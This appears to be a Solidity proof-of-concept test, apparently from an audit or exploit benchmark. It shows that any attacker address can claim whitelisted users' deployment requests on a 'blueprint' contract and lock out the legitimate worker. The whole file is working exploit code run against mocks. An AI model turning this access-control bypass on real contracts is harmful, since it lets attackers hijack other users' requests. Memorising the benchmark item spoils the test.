// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_213_L04_r2 is ExhibitHarness {
    MockERC721 private nft;

    address private constant VICTIM1 = address(0xB0B1);
    address private constant VICTIM2 = address(0xB0B2);
    address private constant ATTACKER = address(0xBAD);
    address private constant LEGIT_WORKER = address(0xC0FFEE);

    bytes32 private constant PROJ1 = bytes32(uint256(1));
    bytes32 private constant PROJ2 = bytes32(uint256(2));

    string private constant PROPOSAL = "base64proposal";
    string private constant SERVER = "https://server";

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        nft.mint(VICTIM1, 1);
        nft.mint(VICTIM2, 2);

        blueprint.addWhitelistAddress(VICTIM1);
        blueprint.addWhitelistAddress(VICTIM2);
    }

    function _createWhitelistRequest(address victim, bytes32 pid, uint256 tokenId)
        private
        returns (bytes32 requestID)
    {
        vm.prank(victim);
        requestID = blueprint.createAgentWithWhitelistUsers(
            pid, PROPOSAL, address(0), SERVER, tokenId
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setup();

        bytes32 req1 = _createWhitelistRequest(VICTIM1, PROJ1, 1);
        bytes32 req2 = _createWhitelistRequest(VICTIM2, PROJ2, 2);

        bytes4 sel = bytes4(keccak256("submitDeploymentRequest(bytes32,bytes32)"));

        // Before attack: a legitimate worker can claim a fresh whitelist request.
        bytes memory data1 = abi.encodeWithSelector(sel, PROJ1, req1);
        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe("submitDeploymentRequest", address(blueprint), data1);
        assertTrue(okBefore, "legit claim before attack failed");

        // Attack: arbitrary attacker claims the second whitelist request as worker.
        vm.prank(ATTACKER);
        bool accepted = blueprint.submitDeploymentRequest(PROJ2, req2);
        assertTrue(accepted, "attacker claim failed");

        // After attack: the legitimate worker can no longer claim the fresh request.
        bytes memory data2 = abi.encodeWithSelector(sel, PROJ2, req2);
        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe("submitDeploymentRequest", address(blueprint), data2);
        assertFalse(okAfter, "legit claim after attack should revert");
    }
}
